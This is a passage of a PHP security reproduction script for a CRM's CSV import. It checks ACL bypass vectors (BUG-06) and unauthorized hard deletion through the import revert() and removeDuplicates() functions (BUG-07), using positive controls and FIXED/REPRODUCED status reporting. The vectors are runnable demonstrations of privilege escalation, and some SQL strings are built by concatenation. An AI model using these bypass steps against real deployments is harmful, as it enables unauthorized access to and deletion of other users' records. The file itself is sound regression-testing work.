            'name' => 'BUG06 Hijacked Assignment Opp',
            'assignedUserId' => $victimUser->getId(),
        ])
        ->findOne();
    $assignBypassed = $hijackedOpp !== null;

    // Vector C: Low-priv user with Contact emailAddress/phoneNumber edit='no' uses synthetic multi-columns.
    // Self-assign via defaultValues so assignmentPermission=no never masks an unfixed synthetic-field ACL bypass.
    $synthCsv = "firstName,lastName,emailAddress2,phoneNumberMobile\n"
        . "BUG06,SynthFieldBypass,bypassed-bug06@example.test,+15559990006\n";
    $synthAtt = reproCreateCsvAttachment($userEm, 'bug06-synth.csv', $synthCsv);
    $resultC = null;
    $synthErrorMsg = '';
    try {
        $importC = $userApp->getInjectableFactory()->create(ImportTool::class);
        $importC
            ->setUser($loggedInUser)
            ->setEntityType(Contact::ENTITY_TYPE)
            ->setParams(
                ImportParams::create()
                    ->withHeaderRow(true)
                    ->withDefaultValues(['assignedUserId' => $loggedInUser->getId()])
            )
            ->setAttachmentId($synthAtt->getId())
            ->setAttributeList(['firstName', 'lastName', 'emailAddress2', 'phoneNumberMobile']);
        $resultC = $importC->run();
    } catch (Forbidden $e) {
        $synthErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $inspectC = $inspectImportRun($resultC, $synthErrorMsg, 'VectorC');
    $synthContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where(['lastName' => 'SynthFieldBypass'])
        ->findOne();
    $synthEmailWritten = false;
    $synthPhoneWritten = false;
    if ($synthContact !== null) {
        $synthEmailCount = (int) $em->getSqlExecutor()
            ->execute(
                "SELECT COUNT(*) FROM entity_email_address WHERE entity_type = 'Contact' AND entity_id = '"
                . $synthContact->getId() . "' AND deleted = 0"
            )
            ->fetchColumn();
        $synthPhoneCount = (int) $em->getSqlExecutor()
            ->execute(
                "SELECT COUNT(*) FROM entity_phone_number WHERE entity_type = 'Contact' AND entity_id = '"
                . $synthContact->getId() . "' AND deleted = 0"
            )
            ->fetchColumn();
        $synthEmailWritten = $synthEmailCount > 0;
        $synthPhoneWritten = $synthPhoneCount > 0;
    }
    $synthBypassed = $synthEmailWritten || $synthPhoneWritten;

    // Vector D: Low-priv user with Account read='no' resolves unreadable Account by name via accountName.
    // Self-assign via defaultValues so assignmentPermission=no never masks an unfixed foreign-lookup bypass.
    $foreignCsv = "firstName,lastName,accountName\n"
        . "BUG06,BlindForeignLookup,{$secretAccountName}\n";
    $foreignAtt = reproCreateCsvAttachment($userEm, 'bug06-foreign.csv', $foreignCsv);
    $resultD = null;
    $foreignErrorMsg = '';
    try {
        $importD = $userApp->getInjectableFactory()->create(ImportTool::class);
        $importD
            ->setUser($loggedInUser)
            ->setEntityType(Contact::ENTITY_TYPE)
            ->setParams(
                ImportParams::create()
                    ->withHeaderRow(true)
                    ->withDefaultValues(['assignedUserId' => $loggedInUser->getId()])
            )
            ->setAttachmentId($foreignAtt->getId())
            ->setAttributeList(['firstName', 'lastName', 'accountName']);
        $resultD = $importD->run();
    } catch (Forbidden $e) {
        $foreignErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $inspectD = $inspectImportRun($resultD, $foreignErrorMsg, 'VectorD');
    $foreignContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where(['lastName' => 'BlindForeignLookup'])
        ->findOne();
    $foreignLinkedAccountId = $foreignContact?->get('accountId');
    $foreignBypassed = $foreignLinkedAccountId === $secretAccountId;

    $unexpectedErrors = array_values(array_filter([
        $inspectA['unexpectedError'],
        $inspectB['unexpectedError'],
        $inspectC['unexpectedError'],
        $inspectD['unexpectedError'],
    ], static fn (?string $err): bool => $err !== null));

    $bypassedVectors = [];
    if ($noteBypassed) {
        $bypassedVectors[] = 'A:note-on-forbidden-account';
    }
    if ($assignBypassed) {
        $bypassedVectors[] = 'B:assignment-permission-no';
    }
    if ($synthBypassed) {
        $bypassedVectors[] = 'C:synthetic-email-phone-edit-no';
    }
    if ($foreignBypassed) {
        $bypassedVectors[] = 'D:foreign-accountName-read-no';
    }

    if (!$positiveControlPassed || $unexpectedErrors !== []) {
        $status = 'ERROR';
    } elseif ($bypassedVectors === []) {
        $status = 'FIXED';
    } else {
        $status = 'REPRODUCED';
    }

    return [
        'bugId' => BUG_06_ID,
        'status' => $status,
        'expected' => 'All positive controls succeed (low-priv self-assigned Contact + authorized Note on readable '
            . 'Account, Opportunity with assignedUserId, Contact with emailAddress2/phoneNumberMobile, and Contact '
            . 'with accountName lookup on readable Account), and CSV Import blocks all 4 low-privilege ACL bypasses '
            . 'without unexpected errors: (A) Note on unreadable Account, '
            . '(B) cross-user assignment with assignmentPermission=no, '
            . '(C) synthetic emailAddress2/phoneNumberMobile with edit=no, '
            . '(D) foreign accountName lookup on unreadable Account.',
        'actual' => sprintf(
            'PositiveControls=%s (lowPrivContact=%s, authNote=%s, authOpp=%s, authSynth=%s, authForeign=%s); '
            . 'unexpectedErrors=%d; bypassed %d/4 vectors [%s]: '
            . 'A(noteOnForbiddenAccount)=%s, B(assignmentNo)=%s, C(synthEmail=%s,synthPhone=%s), '
            . 'D(foreignLookupAccountId=%s).',
            $positiveControlPassed ? 'PASS' : 'FAIL',
            $lowPrivCtrlPassed ? 'PASS' : 'FAIL',
            $authCtrlNotePassed ? 'PASS' : 'FAIL',
            $authCtrlOppPassed ? 'PASS' : 'FAIL',
            $authCtrlSynthPassed ? 'PASS' : 'FAIL',
            $authCtrlForeignPassed ? 'PASS' : 'FAIL',
            count($unexpectedErrors),
            count($bypassedVectors),
            $bypassedVectors === [] ? 'none' : implode(', ', $bypassedVectors),
            $noteBypassed ? 'BYPASSED' : 'BLOCKED',
            $assignBypassed ? 'BYPASSED' : 'BLOCKED',
            $synthEmailWritten ? 'BYPASSED' : 'BLOCKED',
            $synthPhoneWritten ? 'BYPASSED' : 'BLOCKED',
            is_string($foreignLinkedAccountId) ? $foreignLinkedAccountId : 'null',
        ),
        'evidence' => [
            'secretAccountId' => $secretAccountId,
            'readableAccountId' => $readableAccountId,
            'lowPrivUserId' => $lowPrivUser->getId(),
            'authorizedUserId' => $authorizedUser->getId(),
            'victimUserId' => $victimUser->getId(),
            'positiveControl' => [
                'passed' => $positiveControlPassed,
                'lowPrivBasicContact' => [
                    'passed' => $lowPrivCtrlPassed,
                    'importId' => $ctrlResult?->getId(),
                    'countCreated' => $ctrlCountCreated,
                    'countError' => $ctrlCountError,
                    'contactId' => $ctrlContact?->getId(),
                    'exception' => $ctrlErrorMsg,
                ],
                'authorizedNoteOnReadableAccount' => [
                    'passed' => $authCtrlNotePassed,
                    'importId' => $authCtrlNoteResult?->getId(),
                    'countCreated' => $authCtrlNoteCountCreated,
                    'countError' => $authCtrlNoteCountError,
                    'noteId' => $authCtrlCreatedNote?->getId(),
                    'exception' => $authCtrlNoteErrorMsg,
                ],
                'authorizedOpportunityWithAssignedUser' => [
                    'passed' => $authCtrlOppPassed,
                    'importId' => $authCtrlOppResult?->getId(),
                    'countCreated' => $authCtrlOppCountCreated,
                    'countError' => $authCtrlOppCountError,
                    'opportunityId' => $authCtrlCreatedOpp?->getId(),
                    'exception' => $authCtrlOppErrorMsg,
                ],
                'authorizedContactSyntheticEmailPhone' => [
                    'passed' => $authCtrlSynthPassed,
                    'importId' => $authCtrlSynthResult?->getId(),
                    'countCreated' => $authCtrlSynthCountCreated,
                    'countError' => $authCtrlSynthCountError,
                    'contactId' => $authCtrlSynthContact?->getId(),
                    'emailWritten' => $authCtrlSynthEmailWritten,
                    'phoneWritten' => $authCtrlSynthPhoneWritten,
                    'exception' => $authCtrlSynthErrorMsg,
                ],
                'authorizedContactForeignAccountLookup' => [
                    'passed' => $authCtrlForeignPassed,
                    'importId' => $authCtrlForeignResult?->getId(),
                    'countCreated' => $authCtrlForeignCountCreated,
                    'countError' => $authCtrlForeignCountError,
                    'contactId' => $authCtrlForeignContact?->getId(),
                    'linkedAccountId' => is_string($authCtrlForeignLinkedAccountId)
                        ? $authCtrlForeignLinkedAccountId
                        : null,
                    'exception' => $authCtrlForeignErrorMsg,
                ],
            ],
            'vectorA_noteBypassed' => $noteBypassed,
            'vectorA_createdNoteId' => $createdNote?->getId(),
            'vectorA_exception' => $noteErrorMsg,
            'vectorA_importResult' => $inspectA,
            'vectorB_assignBypassed' => $assignBypassed,
            'vectorB_hijackedOppId' => $hijackedOpp?->getId(),
            'vectorB_exception' => $assignErrorMsg,
            'vectorB_importResult' => $inspectB,
            'vectorC_synthBypassed' => $synthBypassed,
            'vectorC_emailWritten' => $synthEmailWritten,
            'vectorC_phoneWritten' => $synthPhoneWritten,
            'vectorC_exception' => $synthErrorMsg,
            'vectorC_importResult' => $inspectC,
            'vectorD_foreignBypassed' => $foreignBypassed,
            'vectorD_linkedAccountId' => $foreignLinkedAccountId,
            'vectorD_exception' => $foreignErrorMsg,
            'vectorD_importResult' => $inspectD,
            'unexpectedErrors' => $unexpectedErrors,
            'bypassedCount' => count($bypassedVectors),
            'bypassedVectors' => $bypassedVectors,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-07: Import\Service::revert() AND Import\Service::removeDuplicates() permanently hard-delete
 * imported records without checking entity-type DELETE scope ACL or per-record checkEntityDelete()
 * — verified with:
 *   - Authorized positive controls (Contact delete='all') for BOTH revert() and removeDuplicates().
 *   - User A (Contact delete='no'): scope-level denial on User A's own Contacts (both must throw Forbidden).
 *   - User B (Contact delete='own'): record-level denial on Contacts reassigned to Admin (neither may delete Admin's row).
 *
 * @return array<string, mixed>
 */
function runBug07ImportServiceRevertDeleteAcl(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_07_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $admin = $em->getRDBRepositoryByClass(User::class)
        ->where([User::FIELD_USER_NAME => $adminUser])
        ->findOne();
    if ($admin === null) {
        throw new RuntimeException("BUG-07 setup failed: admin user '{$adminUser}' not found.");
    }

    $password = 'QaBug07Pass!123';

    // Positive controls: authorized user (Import=yes, Contact create/read/edit/delete=all) verifies BOTH
    // revert() AND removeDuplicates() succeed when properly authorized.
    $authorizedUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug07_authorized',
        $password,
        [
            ImportEntity::ENTITY_TYPE => true,
            Contact::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
                Table::ACTION_DELETE => Table::LEVEL_ALL,
            ],
        ],
    );

    $authApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug07_authorized', $password);
    /** @var EntityManager $authEm */
    $authEm = $authApp->getContainer()->getByClass(EntityManager::class);
    /** @var User $authLoggedInUser */
    $authLoggedInUser = $authApp->getContainer()->getByClass(User::class);

    // Positive Control A: authorized revert().
    $ctrlCsv = "firstName,lastName\nBUG07Ctrl,AuthorizedRevert\n";
    $ctrlAtt = reproCreateCsvAttachment($authEm, 'bug07-ctrl-revert.csv', $ctrlCsv);
    $ctrlImportTool = $authApp->getInjectableFactory()->create(ImportTool::class);
    $ctrlImportTool
        ->setUser($authLoggedInUser)
        ->setEntityType(Contact::ENTITY_TYPE)
        ->setParams(
            ImportParams::create()
                ->withHeaderRow(true)
                ->withDefaultValues(['assignedUserId' => $authLoggedInUser->getId()])
        )
        ->setAttachmentId($ctrlAtt->getId())
        ->setAttributeList(['firstName', 'lastName']);
    $ctrlImportResult = $ctrlImportTool->run();
    $ctrlImportId = $ctrlImportResult->getId();
    if ($ctrlImportId === null || $ctrlImportId === '' || $ctrlImportResult->getCountCreated() !== 1) {
        throw new RuntimeException('BUG-07 control revert setup failed: authorized Contact import did not create 1 row.');
    }

    $ctrlContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where([
            'firstName' => 'BUG07Ctrl',
            'lastName' => 'AuthorizedRevert',
        ])
        ->findOne();
    if ($ctrlContact === null) {
        throw new RuntimeException('BUG-07 control revert setup failed: authorized Contact not found in MariaDB.');
    }
    $ctrlContactId = $ctrlContact->getId();

    $ctrlRevertException = '';
    try {
        $authApp->getInjectableFactory()->create(ImportService::class)->revert($ctrlImportId);
    } catch (Forbidden $e) {
        $ctrlRevertException = get_class($e) . ': ' . $e->getMessage();
    }

    $ctrlRemainingActiveRows = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$ctrlContactId}' AND deleted = 0")
        ->fetchColumn();
    $positiveControlRevertPassed = $ctrlRevertException === '' && $ctrlRemainingActiveRows === 0;

    // Positive Control B: authorized removeDuplicates().
    $ctrlExistingContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'BUG07CtrlDup',
        'lastName' => 'AuthorizedDuplicate',
        'assignedUserId' => $admin->getId(),
    ]);
    $ctrlExistingContactId = $ctrlExistingContact->getId();

    $ctrlDupCsv = "firstName,lastName\nBUG07CtrlDup,AuthorizedDuplicate\n";
    $ctrlDupAtt = reproCreateCsvAttachment($authEm, 'bug07-ctrl-remove-duplicates.csv', $ctrlDupCsv);
    $ctrlDupImportTool = $authApp->getInjectableFactory()->create(ImportTool::class);
    $ctrlDupImportTool
        ->setUser($authLoggedInUser)
        ->setEntityType(Contact::ENTITY_TYPE)
        ->setParams(
            ImportParams::create()
                ->withHeaderRow(true)
                ->withSkipDuplicateChecking(false)
                ->withDefaultValues(['assignedUserId' => $authLoggedInUser->getId()])
        )
        ->setAttachmentId($ctrlDupAtt->getId())
        ->setAttributeList(['firstName', 'lastName']);
    $ctrlDupImportResult = $ctrlDupImportTool->run();
    $ctrlDupImportId = $ctrlDupImportResult->getId();

    if (
        $ctrlDupImportId === null
        || $ctrlDupImportId === ''
        || $ctrlDupImportResult->getCountCreated() !== 1
        || $ctrlDupImportResult->getCountDuplicate() !== 1
    ) {
        throw new RuntimeException(sprintf(
            'BUG-07 control removeDuplicates setup failed: expected 1 created & 1 duplicate Contact, got created=%d, duplicate=%d.',
            $ctrlDupImportResult->getCountCreated(),
            $ctrlDupImportResult->getCountDuplicate(),
        ));
    }

    $ctrlDupContactIdRaw = $em->getSqlExecutor()
        ->execute(
            "SELECT entity_id FROM import_entity WHERE import_id = '{$ctrlDupImportId}' "
            . "AND entity_type = 'Contact' AND is_duplicate = 1 LIMIT 1"
        )
        ->fetchColumn();
    if (!is_string($ctrlDupContactIdRaw) || $ctrlDupContactIdRaw === '' || $ctrlDupContactIdRaw === $ctrlExistingContactId) {
        throw new RuntimeException('BUG-07 control removeDuplicates setup failed: import_entity.is_duplicate=1 Contact not found.');
    }
    $ctrlDupContactId = $ctrlDupContactIdRaw;

    $ctrlRemoveDupException = '';
    try {
        $authApp->getInjectableFactory()->create(ImportService::class)->removeDuplicates($ctrlDupImportId);
    } catch (Forbidden $e) {
        $ctrlRemoveDupException = get_class($e) . ': ' . $e->getMessage();
    }

    $ctrlDupRemainingActiveRows = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$ctrlDupContactId}' AND deleted = 0")
        ->fetchColumn();
    $ctrlExistingRemainingActiveRows = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$ctrlExistingContactId}' AND deleted = 0")
        ->fetchColumn();
    $positiveControlRemoveDupPassed = $ctrlRemoveDupException === ''
        && $ctrlDupRemainingActiveRows === 0
        && $ctrlExistingRemainingActiveRows === 1;

    $positiveControlsPassed = $positiveControlRevertPassed && $positiveControlRemoveDupPassed;

    // User A (scope-level denial): Import=yes, Contact create=yes, read=own, edit=own, delete=no.
    // Imported Contacts are assigned to User A so User A owns them and is ONLY denied by Contact delete=no scope ACL.
    $userA = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug07_nodelete',
        $password,
        [
            ImportEntity::ENTITY_TYPE => true,
            Contact::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ],
    );

    $userAApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug07_nodelete', $password);
    /** @var EntityManager $userAEm */
    $userAEm = $userAApp->getContainer()->getByClass(EntityManager::class);
    /** @var User $userALoggedIn */
    $userALoggedIn = $userAApp->getContainer()->getByClass(User::class);

    // User A Sub-check 1: Import\Service::revert() (scope-level Contact delete=no).
    $userARevertCsv = "firstName,lastName\nBUG07UserA,ScopeNoDeleteRevert\n";
    $userARevertAtt = reproCreateCsvAttachment($userAEm, 'bug07-usera-revert.csv', $userARevertCsv);
    $userARevertImportTool = $userAApp->getInjectableFactory()->create(ImportTool::class);
    $userARevertImportTool
        ->setUser($userALoggedIn)
        ->setEntityType(Contact::ENTITY_TYPE)
        ->setParams(
            ImportParams::create()
                ->withHeaderRow(true)
                ->withDefaultValues(['assignedUserId' => $userALoggedIn->getId()])
        )
        ->setAttachmentId($userARevertAtt->getId())
        ->setAttributeList(['firstName', 'lastName']);
    $userARevertImportResult = $userARevertImportTool->run();
    $userARevertImportId = $userARevertImportResult->getId();
    if ($userARevertImportId === null || $userARevertImportId === '' || $userARevertImportResult->getCountCreated() !== 1) {
        throw new RuntimeException('BUG-07 User A revert setup failed: ImportTool::run() did not create 1 Contact.');
    }

    $userARevertContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where([
            'firstName' => 'BUG07UserA',
            'lastName' => 'ScopeNoDeleteRevert',
        ])
        ->findOne();
    if ($userARevertContact === null) {
        throw new RuntimeException('BUG-07 User A revert setup failed: imported Contact not found.');
    }
    $userARevertContact->set('assignedUserId', $userA->getId());
    $em->saveEntity($userARevertContact);
    $userARevertContactId = $userARevertContact->getId();

    $userARevertException = '';
    $userARevertThrewForbidden = false;
    try {
        $userAApp->getInjectableFactory()->create(ImportService::class)->revert($userARevertImportId);
    } catch (Forbidden $e) {
        $userARevertThrewForbidden = true;
        $userARevertException = get_class($e) . ': ' . $e->getMessage();
    }

    $userARevertRemainingActive = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userARevertContactId}' AND deleted = 0")
        ->fetchColumn();
    $userARevertRemainingAny = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userARevertContactId}'")
        ->fetchColumn();

    // User A Sub-check 2: Import\Service::removeDuplicates() (scope-level Contact delete=no).
    $userAExistingContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'BUG07UserADup',
        'lastName' => 'ScopeNoDeleteDup',
        'assignedUserId' => $userA->getId(),
    ]);
    $userAExistingContactId = $userAExistingContact->getId();

    $userADupCsv = "firstName,lastName\nBUG07UserADup,ScopeNoDeleteDup\n";
    $userADupAtt = reproCreateCsvAttachment($userAEm, 'bug07-usera-remove-duplicates.csv', $userADupCsv);
    $userADupImportTool = $userAApp->getInjectableFactory()->create(ImportTool::class);
    $userADupImportTool
        ->setUser($userALoggedIn)
        ->setEntityType(Contact::ENTITY_TYPE)
        ->setParams(
            ImportParams::create()
                ->withHeaderRow(true)
                ->withSkipDuplicateChecking(false)
                ->withDefaultValues(['assignedUserId' => $userALoggedIn->getId()])
        )
        ->setAttachmentId($userADupAtt->getId())
        ->setAttributeList(['firstName', 'lastName']);
    $userADupImportResult = $userADupImportTool->run();
    $userADupImportId = $userADupImportResult->getId();
    if (
        $userADupImportId === null
        || $userADupImportId === ''
        || $userADupImportResult->getCountCreated() !== 1
        || $userADupImportResult->getCountDuplicate() !== 1
    ) {
        throw new RuntimeException(sprintf(
            'BUG-07 User A removeDuplicates setup failed: expected 1 created & 1 duplicate, got created=%d, duplicate=%d.',
            $userADupImportResult->getCountCreated(),
            $userADupImportResult->getCountDuplicate(),
        ));
    }

    $userADupContactIdRaw = $em->getSqlExecutor()
        ->execute(
            "SELECT entity_id FROM import_entity WHERE import_id = '{$userADupImportId}' "
            . "AND entity_type = 'Contact' AND is_duplicate = 1 LIMIT 1"
        )
        ->fetchColumn();
    if (!is_string($userADupContactIdRaw) || $userADupContactIdRaw === '' || $userADupContactIdRaw === $userAExistingContactId) {
        throw new RuntimeException('BUG-07 User A removeDuplicates setup failed: import_entity.is_duplicate=1 Contact not found.');
    }
    $userADupContactId = $userADupContactIdRaw;

    $userADupContact = $em->getRDBRepositoryByClass(Contact::class)->getById($userADupContactId);
    if ($userADupContact === null) {
        throw new RuntimeException("BUG-07 User A removeDuplicates setup failed: Contact '{$userADupContactId}' not found.");
    }
    $userADupContact->set('assignedUserId', $userA->getId());
    $em->saveEntity($userADupContact);

    $userADupException = '';
    $userADupThrewForbidden = false;
    try {
        $userAApp->getInjectableFactory()->create(ImportService::class)->removeDuplicates($userADupImportId);
    } catch (Forbidden $e) {
        $userADupThrewForbidden = true;
        $userADupException = get_class($e) . ': ' . $e->getMessage();
    }

    $userADupRemainingActive = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userADupContactId}' AND deleted = 0")
        ->fetchColumn();
    $userADupRemainingAny = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userADupContactId}'")
        ->fetchColumn();

    // User B (record-level denial): Import=yes, Contact create=yes, read=own, edit=own, delete=own.
    // User B HAS scope-level Contact delete permission (`own`), so a scope-only partial fix will NOT block User B.
    // Admin reassigns User B's imported Contacts to Admin before User B invokes revert() and removeDuplicates().
    $userB = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug07_deleteown',
        $password,
        [
            ImportEntity::ENTITY_TYPE => true,
            Contact::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
                Table::ACTION_DELETE => Table::LEVEL_OWN,
            ],
        ],
    );

    $userBApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug07_deleteown', $password);
    /** @var EntityManager $userBEm */
    $userBEm = $userBApp->getContainer()->getByClass(EntityManager::class);
    /** @var User $userBLoggedIn */
    $userBLoggedIn = $userBApp->getContainer()->getByClass(User::class);

    // User B Sub-check 1: Import\Service::revert() (record-level Contact delete=own on Admin-reassigned Contact).
    $userBRevertCsv = "firstName,lastName\nBUG07UserB,RecordOwnDeleteRevert\n";
    $userBRevertAtt = reproCreateCsvAttachment($userBEm, 'bug07-userb-revert.csv', $userBRevertCsv);
    $userBRevertImportTool = $userBApp->getInjectableFactory()->create(ImportTool::class);
    $userBRevertImportTool
        ->setUser($userBLoggedIn)
        ->setEntityType(Contact::ENTITY_TYPE)
        ->setParams(
            ImportParams::create()
                ->withHeaderRow(true)
                ->withDefaultValues(['assignedUserId' => $userBLoggedIn->getId()])
        )
        ->setAttachmentId($userBRevertAtt->getId())
        ->setAttributeList(['firstName', 'lastName']);
    $userBRevertImportResult = $userBRevertImportTool->run();
    $userBRevertImportId = $userBRevertImportResult->getId();
    if ($userBRevertImportId === null || $userBRevertImportId === '' || $userBRevertImportResult->getCountCreated() !== 1) {
        throw new RuntimeException('BUG-07 User B revert setup failed: ImportTool::run() did not create 1 Contact.');
    }

    $userBRevertContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where([
            'firstName' => 'BUG07UserB',
            'lastName' => 'RecordOwnDeleteRevert',
        ])
        ->findOne();
    if ($userBRevertContact === null) {
        throw new RuntimeException('BUG-07 User B revert setup failed: imported Contact not found.');
    }
    $userBRevertContact->set('assignedUserId', $admin->getId());
    $em->saveEntity($userBRevertContact);
    $userBRevertContactId = $userBRevertContact->getId();

    $userBRevertException = '';
    $userBRevertThrewForbidden = false;
    try {
        $userBApp->getInjectableFactory()->create(ImportService::class)->revert($userBRevertImportId);
    } catch (Forbidden $e) {
        $userBRevertThrewForbidden = true;
        $userBRevertException = get_class($e) . ': ' . $e->getMessage();
    }

    $userBRevertRemainingActive = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userBRevertContactId}' AND deleted = 0")
        ->fetchColumn();
    $userBRevertRemainingAny = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userBRevertContactId}'")
        ->fetchColumn();

    // User B Sub-check 2: Import\Service::removeDuplicates() (record-level Contact delete=own on Admin-reassigned Contact).
    $userBExistingContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'BUG07UserBDup',
        'lastName' => 'RecordOwnDeleteDup',
        'assignedUserId' => $admin->getId(),
    ]);
    $userBExistingContactId = $userBExistingContact->getId();

    $userBDupCsv = "firstName,lastName\nBUG07UserBDup,RecordOwnDeleteDup\n";
    $userBDupAtt = reproCreateCsvAttachment($userBEm, 'bug07-userb-remove-duplicates.csv', $userBDupCsv);
    $userBDupImportTool = $userBApp->getInjectableFactory()->create(ImportTool::class);
    $userBDupImportTool
        ->setUser($userBLoggedIn)
        ->setEntityType(Contact::ENTITY_TYPE)
        ->setParams(
            ImportParams::create()
                ->withHeaderRow(true)
                ->withSkipDuplicateChecking(false)
                ->withDefaultValues(['assignedUserId' => $userBLoggedIn->getId()])
        )
        ->setAttachmentId($userBDupAtt->getId())
        ->setAttributeList(['firstName', 'lastName']);
    $userBDupImportResult = $userBDupImportTool->run();
    $userBDupImportId = $userBDupImportResult->getId();
    if (
        $userBDupImportId === null
        || $userBDupImportId === ''
        || $userBDupImportResult->getCountCreated() !== 1
        || $userBDupImportResult->getCountDuplicate() !== 1
    ) {
        throw new RuntimeException(sprintf(
            'BUG-07 User B removeDuplicates setup failed: expected 1 created & 1 duplicate, got created=%d, duplicate=%d.',
            $userBDupImportResult->getCountCreated(),
            $userBDupImportResult->getCountDuplicate(),
        ));
    }

    $userBDupContactIdRaw = $em->getSqlExecutor()
        ->execute(
            "SELECT entity_id FROM import_entity WHERE import_id = '{$userBDupImportId}' "
            . "AND entity_type = 'Contact' AND is_duplicate = 1 LIMIT 1"
        )
        ->fetchColumn();
    if (!is_string($userBDupContactIdRaw) || $userBDupContactIdRaw === '' || $userBDupContactIdRaw === $userBExistingContactId) {
        throw new RuntimeException('BUG-07 User B removeDuplicates setup failed: import_entity.is_duplicate=1 Contact not found.');
    }
    $userBDupContactId = $userBDupContactIdRaw;

    $userBDupContact = $em->getRDBRepositoryByClass(Contact::class)->getById($userBDupContactId);
    if ($userBDupContact === null) {
        throw new RuntimeException("BUG-07 User B removeDuplicates setup failed: Contact '{$userBDupContactId}' not found.");
    }
    $userBDupContact->set('assignedUserId', $admin->getId());
    $em->saveEntity($userBDupContact);

    $userBDupException = '';
    $userBDupThrewForbidden = false;
    try {
        $userBApp->getInjectableFactory()->create(ImportService::class)->removeDuplicates($userBDupImportId);
    } catch (Forbidden $e) {
        $userBDupThrewForbidden = true;
        $userBDupException = get_class($e) . ': ' . $e->getMessage();
    }

    $userBDupRemainingActive = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userBDupContactId}' AND deleted = 0")
        ->fetchColumn();
    $userBDupRemainingAny = (int) $em->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM contact WHERE id = '{$userBDupContactId}'")
        ->fetchColumn();

    $anyUnauthorizedDeleted = $userARevertRemainingActive === 0
        || $userADupRemainingActive === 0
        || $userBRevertRemainingActive === 0
        || $userBDupRemainingActive === 0;
    $userABlocked = $userARevertRemainingActive === 1
        && $userADupRemainingActive === 1
        && $userARevertThrewForbidden
        && $userADupThrewForbidden;
    $userBBlocked = $userBRevertRemainingActive === 1
        && $userBDupRemainingActive === 1;

    if (!$positiveControlsPassed) {
        $status = 'ERROR';
    } elseif ($anyUnauthorizedDeleted) {
        $status = 'REPRODUCED';
    } elseif ($userABlocked && $userBBlocked) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_07_ID,
        'status' => $status,
        'expected' => 'Authorized user (Contact delete=all) succeeds on BOTH revert() and removeDuplicates() '
            . '(positive controls); User A (Contact delete=no, scope-level) throws Forbidden and preserves rows on '
            . 'BOTH revert() and removeDuplicates(); User B (Contact delete=own, record-level) preserves Admin\'s '
            . 'reassigned Contacts (remainingActive=1) on BOTH revert() and removeDuplicates().',
        'actual' => sprintf(
            'PositiveControls(revert=%s [rem=%d], removeDuplicates=%s [dupRem=%d, origRem=%d]); '
            . 'UserA(delete=no): revert(forbidden=%s, rem=%d), removeDuplicates(forbidden=%s, rem=%d); '
            . 'UserB(delete=own, Admin-reassigned): revert(forbidden=%s, rem=%d), removeDuplicates(forbidden=%s, rem=%d).',
            $positiveControlRevertPassed ? 'PASS' : 'FAIL',
            $ctrlRemainingActiveRows,
            $positiveControlRemoveDupPassed ? 'PASS' : 'FAIL',
            $ctrlDupRemainingActiveRows,
            $ctrlExistingRemainingActiveRows,
            $userARevertThrewForbidden ? 'YES' : 'NO',
            $userARevertRemainingActive,
            $userADupThrewForbidden ? 'YES' : 'NO',
            $userADupRemainingActive,
            $userBRevertThrewForbidden ? 'YES' : 'NO',
            $userBRevertRemainingActive,
            $userBDupThrewForbidden ? 'YES' : 'NO',
            $userBDupRemainingActive,
        ),
        'evidence' => [
            'positiveControl' => [
                'passed' => $positiveControlsPassed,
                'authorizedUserId' => $authorizedUser->getId(),
                'revert' => [
                    'passed' => $positiveControlRevertPassed,
                    'importId' => $ctrlImportId,
                    'contactId' => $ctrlContactId,
                    'revertException' => $ctrlRevertException,
                    'remainingActiveRows' => $ctrlRemainingActiveRows,
                ],
                'removeDuplicates' => [
                    'passed' => $positiveControlRemoveDupPassed,
                    'importId' => $ctrlDupImportId,
                    'existingContactId' => $ctrlExistingContactId,
                    'duplicateContactId' => $ctrlDupContactId,
